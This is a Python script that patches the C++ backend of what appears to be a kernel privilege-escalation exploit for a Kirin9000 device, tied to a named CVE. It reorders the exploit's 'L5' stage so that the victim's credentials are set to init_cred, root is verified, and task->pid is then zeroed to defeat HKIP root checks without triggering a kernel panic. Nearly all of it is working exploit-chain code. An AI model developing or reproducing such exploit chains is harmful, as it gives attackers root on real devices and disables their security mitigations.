#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Reorder the L5 chain so the pid-0 write is last and the victim is never
killed after it:

  cred=init_cred  ->  verify uid 0 (the victim reports it over a pipe; nothing
  in read/getuid/write reaches hkip_check_*)  ->  task->pid = 0 (durability)
  -> return Rooted, no kill.

Rationale: the nova6 port's target.h says "pid==0 is the idle skip; do not zero
it or do_exit panics", and our own pstore shows exactly that -- the victim
(pid:0) took a signal, went get_signal -> do_group_exit -> do_exit, and panicked.
Verifying before the pid write keeps the retire path safe.
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

a = s.index('            const int32_t pid0_ok =')
b = s.index('            pr_info("L5: route verdict pid0=%d cred=%d (informational)\\n",')
pid_seg = s[a:b]

# pid_seg currently holds the pid0 write; we move it after the verify block.
tail_start = s.index('            support::run_state::complete("w2h");')

head = s[:a]
mid = s[b:tail_start]          # the verdict print + unsetenv + complete
tail = s[tail_start:]

NEW = '''            pr_info("L5: route verdict cred=%d (informational)\\n", cred_ok);
            (void) unsetenv("GLK_ARM_CHILD");
            (void) unsetenv("GLK_TARGET_RAW");
            (void) unsetenv("GLK_PARENT_RAW");
            support::run_state::complete("w2h");
            if (!victim::verify_w2_stage(&w2_context)) {
                /* Safe to retire here: the pid is still real, so do_exit is
                 * fine.  Report the uid we actually saw for the log. */
                pr_warning("L5: victim did not report uid 0; retiring victim\\n");
                const pid_t failed = pipes.release_child();
                if (failed > 0) {
                    kill(-failed, SIGKILL);
                    waitpid(failed, nullptr, 0);
                }
                chain.child_alive = 0;
                pipes.cmd_write.reset();
                pipes.uid_read.reset();
                return VictimRound::Failed;
            }
            pr_success("L5: VICTIM IS uid 0 AND ALIVE (cred=&init_cred landed)\\n");
            /* Durability: disarm HKIP's uid/gid root checks for this task by
             * zeroing task->pid.  Nothing may kill or exit the victim after
             * this point -- do_exit with pid 0 panics the kernel. */
            const int32_t pid0_ok =
                    l5_oracle ? 1
                              : l5_write(child_task + ghostlock::profile::task_pid_off(),
                                         static_cast<uintptr_t>(0xffffff8000000000ULL),
                                         "L5: HKIP pid0");
            pr_info("L5: pid0 write verdict=%d (informational)\\n", pid0_ok);
            chain.ever_rooted = 1;
            return VictimRound::Rooted;
'''

s = head + NEW + tail
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('L5 reordered: cred -> verify -> pid0')
